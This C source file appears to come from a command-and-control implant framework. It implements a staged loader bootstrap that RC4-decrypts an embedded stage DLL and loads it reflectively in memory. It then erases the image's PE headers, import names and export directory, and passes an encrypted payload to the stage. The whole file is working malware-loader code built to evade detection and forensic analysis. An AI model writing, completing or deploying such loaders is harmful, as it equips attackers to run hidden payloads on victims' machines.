#include "bootstrap.h"

#include <windows.h>
#include <winsock2.h>

#include <stdlib.h>

#include "api.h"
#include "reflect.h"
#include "stage_abi.h"
#include "util/rc4.h"
#include "winapi.h"

#define BOOTSTRAP_LOG(...) ((void)0)

int staged_loader_bootstrap(const unsigned char *enc_stage,
                            size_t enc_stage_len,
                            const unsigned char *stage_key,
                            size_t stage_key_len,
                            const unsigned char *enc_payload,
                            size_t enc_payload_len, const unsigned char *key,
                            size_t key_len, int argc, wchar_t **argv) {
  unsigned char *stage = NULL;
  size_t stage_len = 0;
  void *base;
  staged_loader_main_fn stage_main;

  if (c2_win_api_init() != 0 || wl_winapi_init() != 0)
    return -1;
  if (rc4_decrypt_alloc(enc_stage, enc_stage_len, stage_key, stage_key_len,
                        &stage, &stage_len) != 0) {
    BOOTSTRAP_LOG("stager: cannot decrypt stage DLL\n");
    return -1;
  }

  base = reflect_load(stage, stage_len);
  SecureZeroMemory(stage, stage_len);
  free(stage);
  if (base == NULL) {
    BOOTSTRAP_LOG("stager: reflective stage load failed\n");
    return -1;
  }

  stage_main = (staged_loader_main_fn)reflect_export(base, STAGED_LOADER_ENTRY);
  if (stage_main == NULL) {
    BOOTSTRAP_LOG("stager: stage does not export %s\n", STAGED_LOADER_ENTRY);
    return -1;
  }

  /* The entry point is resolved; the mapped image no longer needs its PE
   * headers, import names, or export directory. */
  reflect_wipe_metadata(base);

  return stage_main(argc, argv, enc_payload, enc_payload_len, key, key_len);
}
